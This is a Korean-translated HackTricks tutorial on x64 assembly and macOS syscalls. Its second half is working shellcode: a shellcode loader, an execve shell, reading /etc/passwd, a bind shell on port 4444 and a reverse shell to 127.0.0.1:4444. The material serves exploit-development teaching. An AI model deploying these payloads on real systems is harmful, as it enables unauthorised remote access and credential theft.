# <span class="translation-source-anchor" id="introduction-to-x64"></span>x64 소개

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**x64 소개**

x64는 x86-64 또는 AMD64라고도 하며, x86 명령어 집합 아키텍처의 64비트 확장입니다. 데스크톱 및 서버 컴퓨팅에서 여전히 널리 사용되며 Intel 기반 Mac에 사용되는 아키텍처입니다. Apple 실리콘 Mac은 대신 arm64를 사용합니다. Intel의 아키텍처 설명서에는 아래에 요약된 레지스터, 명령어 집합 및 작동 모드가 정의되어 있습니다. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**레지스터**

x64는 x86 아키텍처를 확장하여 **16개의 범용 레지스터**를 제공하며, 이름은 `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi`, `r8`부터 `r15`까지입니다. 각 레지스터는 **64비트** (8바이트) 값을 저장할 수 있습니다. 이 레지스터에는 호환성 및 특정 작업을 위해 32비트, 16비트, 8비트 하위 레지스터도 있습니다.

1. **`rax`** - 전통적으로 함수의 **반환값**에 사용됩니다.
2. **`rbx`** - 메모리 작업에서 **기준 레지스터**로 자주 사용됩니다.
3. **`rcx`** - 일반적으로 **루프 카운터**로 사용됩니다.
4. **`rdx`** - 확장 산술 연산을 비롯한 다양한 용도로 사용됩니다.
5. **`rbp`** - 스택 프레임의 **베이스 포인터**입니다.
6. **`rsp`** - 스택의 최상단을 추적하는 **스택 포인터**입니다.
7. **`rsi`** 와 **`rdi`** - 문자열/메모리 작업에서 **소스** 및 **대상** 인덱스에 사용됩니다.
8. **`r8`** 부터 **`r15`** 까지 - x64에서 도입된 추가 범용 레지스터입니다.

### <span class="translation-source-anchor" id="calling-convention"></span>**호출 규약**

x64 호출 규약은 운영 체제에 따라 다릅니다. 예를 들면 다음과 같습니다.

- **Windows**: 처음 **네 개의 매개변수**는 **`rcx`**, **`rdx`**, **`r8`**, **`r9`** 레지스터로 전달됩니다. 나머지 매개변수는 스택에 푸시됩니다. 반환값은 **`rax`** 에 저장됩니다.
- **System V(유닉스 계열 시스템에서 일반적으로 사용)**: 처음 **여섯 개의 정수 또는 포인터 매개변수**는 **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, 그리고 **`r9`** 레지스터로 전달됩니다. 반환값도 **`rax`** 에 저장됩니다.

함수 입력이 여섯 개를 초과하면 **나머지는 스택으로 전달됩니다**. 스택 포인터인 **RSP**는 **16바이트 정렬**이어야 합니다. 즉, 호출이 이루어지기 전에 RSP가 가리키는 주소를 16으로 나눌 수 있어야 합니다. 즉, 일반적으로 함수 호출을 하기 전에 셸코드에서 RSP가 올바르게 정렬되도록 해야 합니다. 하지만 실제로는 이 요구 사항을 충족하지 않아도 시스템 호출이 정상적으로 작동하는 경우가 많습니다.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swift의 호출 규약

Swift에는 고유한 **호출 규약**이 있으며, [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)에서 확인할 수 있습니다.

### <span class="translation-source-anchor" id="common-instructions"></span>**일반적인 명령어**

x64 명령어는 이전 x86 명령어와의 호환성을 유지하면서 새로운 명령어를 도입해 다양한 명령어 집합을 제공합니다.

- **`mov`**: 한 **레지스터** 또는 **메모리 위치**의 값을 다른 곳으로 **이동**합니다.
  - 예: `mov rax, rbx` — `rbx`의 값을 `rax`로 옮깁니다.
- **`push`** 및 **`pop`**: 값을 **스택**에 넣거나 스택에서 꺼냅니다.
  - 예: `push rax` — `rax`의 값을 스택에 넣습니다.
  - 예: `pop rax` — 스택 맨 위의 값을 꺼내 `rax`에 넣습니다.
- **`add`** 및 **`sub`**: **덧셈** 및 **뺄셈** 연산입니다.
  - 예: `add rax, rcx` — `rax`와 `rcx`의 값을 더하고 결과를 `rax`에 저장합니다.
- **`mul`** 및 **`div`**: **곱셈** 및 **나눗셈** 연산입니다. 참고: 이 명령어들은 피연산자 사용 방식에 관한 고유한 동작 규칙이 있습니다.
- **`call`** 및 **`ret`**: **함수를 호출**하거나 **함수에서 반환**할 때 사용합니다.
- **`int`**: 소프트웨어 **인터럽트**를 발생시키는 데 사용합니다. 예를 들어, 32비트 x86 Linux에서는 시스템 호출에 `int 0x80`을 사용했습니다.
- **`cmp`**: 두 값을 **비교**하고 그 결과에 따라 CPU 플래그를 설정합니다.
  - 예: `cmp rax, rdx` — `rax`를 `rdx`와 비교합니다.
- **`je`, `jne`, `jl`, `jge`, ...**: 이전 `cmp` 또는 테스트 결과에 따라 제어 흐름을 바꾸는 **조건부 점프** 명령어입니다.
  - 예: `cmp rax, rdx` 명령어 다음에 `je label`을 실행하면 `rax`가 `rdx`와 같을 경우 `label`로 점프합니다.
- **`syscall`**: 일부 x64 시스템(최신 Unix 등)에서 **시스템 호출**에 사용합니다.
- **`sysenter`**: 일부 플랫폼에서 사용하는 최적화된 **시스템 호출** 명령어입니다.

### <span class="translation-source-anchor" id="function-prologue"></span>**함수 프롤로그**

1. **이전 베이스 포인터 푸시**: `push rbp` (호출자의 베이스 포인터를 저장)
2. **현재 스택 포인터를 베이스 포인터로 이동**: `mov rbp, rsp` (현재 함수의 새 베이스 포인터 설정)
3. **지역 변수용 스택 공간 할당**: `sub rsp, <size>` (`<size>`는 필요한 바이트 수)

### <span class="translation-source-anchor" id="function-epilogue"></span>**함수 에필로그**

1. **현재 베이스 포인터를 스택 포인터로 이동**: `mov rsp, rbp` (지역 변수 공간 해제)
2. **스택에서 이전 베이스 포인터 팝**: `pop rbp` (호출자의 베이스 포인터 복원)
3. **반환**: `ret` (호출자에게 제어 흐름을 반환)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>시스템 호출

시스템 호출에는 여러 클래스가 있습니다. [**여기에서 확인할 수 있습니다**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

그런 다음 각 시스템 호출 번호를 [**이 URL에서 확인할 수 있습니다**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

따라서 **Unix/BSD 클래스**의 `open` 시스템 호출(**5**)을 호출하려면 다음 값을 더해야 합니다: `0x2000000`

따라서 open을 호출하는 시스템 호출 번호는 `0x2000005`입니다.

### <span class="translation-source-anchor" id="shellcodes"></span>셸코드

컴파일:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

바이트 추출:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>셸코드를 테스트하는 C 코드</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>셸

다음의 최소 예제는 macOS x86-64 시스템 호출 규약을 사용해 `execve`를 호출합니다:

이에 대응하는 ARM64 구현과 원본 셸코드 소스는 [ARM64 기본 어셈블리 페이지](arm64-basic-assembly.md#shell)를 참조하세요.

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat으로 읽기

목표는 `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`를 실행하는 것입니다. 따라서 두 번째 인수(x1)는 매개변수 배열이며(메모리에서는 주소들의 스택을 의미합니다).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>sh로 명령 실행

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>바인드 셸

[https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)의 바인드 셸, **포트 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>리버스 셸

[https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)에서 시작하는 리버스 셸. **127.0.0.1:4444**로 연결하는 리버스 셸<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Intel - Intel 64 및 IA-32 아키텍처 소프트웨어 개발자 매뉴얼](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444 바인드 셸(널 프리) 셸코드](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444 리버스 셸 셸코드](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
